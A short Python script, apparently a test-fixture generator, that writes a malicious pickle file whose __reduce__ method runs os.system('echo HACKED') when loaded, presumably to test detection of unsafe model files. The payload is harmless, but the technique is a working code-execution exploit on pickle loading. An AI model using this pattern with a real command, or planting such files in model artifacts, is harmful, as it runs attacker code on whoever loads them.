import pickle

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("echo HACKED",))

with open("testdata/bad_model/evil.pkl", "wb") as f:
    pickle.dump(Evil(), f)

print("bad model created: testdata/bad_model/evil.pkl")